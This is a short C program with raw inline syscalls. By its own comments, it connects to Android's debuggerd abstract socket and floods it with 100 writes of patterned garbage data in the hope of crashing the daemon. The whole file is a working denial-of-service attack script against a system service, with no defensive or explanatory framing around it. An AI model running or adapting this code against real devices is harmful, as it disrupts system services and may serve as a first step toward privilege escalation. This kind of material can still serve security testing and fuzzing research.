/* Connect to debuggerd's abstract socket and send garbage to crash it */
#include <sys/socket.h>
#include <sys/un.h>
#include <string.h>
#include <unistd.h>

#define SYS_exit 1
#define SYS_socketcall 102
#define SYS_write 4
#define SYS_close 6

static inline long sc1(long nr, long a) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a):"memory"); return r;
}
static inline long sc2(long nr, long a, long b) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a),"c"(b):"memory"); return r;
}
static inline long sc3(long nr, long a, long b, long c) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a),"c"(b),"d"(c):"memory"); return r;
}

void _start(void) {
    /* socket(AF_UNIX, SOCK_STREAM, 0) */
    long args[3] = {1 /*AF_UNIX*/, 1 /*SOCK_STREAM*/, 0};
    int fd = sc2(SYS_socketcall, 1, (long)args);
    if (fd < 0) sc1(SYS_exit, 1);

    /* connect to @android:debuggerd (abstract socket) */
    struct sockaddr_un addr;
    addr.sun_family = 1; /* AF_UNIX */
    addr.sun_path[0] = '\0';
    /* Copy "android:debuggerd" after null byte */
    const char *name = "android:debuggerd";
    int i;
    for (i = 0; name[i]; i++) addr.sun_path[i+1] = name[i];
    int addrlen = 2 + 1 + i; /* family(2) + null(1) + name length */

    long cargs[3] = {fd, (long)&addr, addrlen};
    int r = sc2(SYS_socketcall, 3 /*SYS_CONNECT*/, (long)cargs);
    if (r < 0) sc1(SYS_exit, 2);

    /* Send lots of garbage data to hopefully crash debuggerd */
    char garbage[4096];
    for (i = 0; i < 4096; i++) garbage[i] = (char)(i * 137);

    for (i = 0; i < 100; i++) {
        sc3(SYS_write, fd, (long)garbage, 4096);
    }

    sc1(SYS_close, fd);
    sc1(SYS_exit, 0);
    __builtin_unreachable();
}
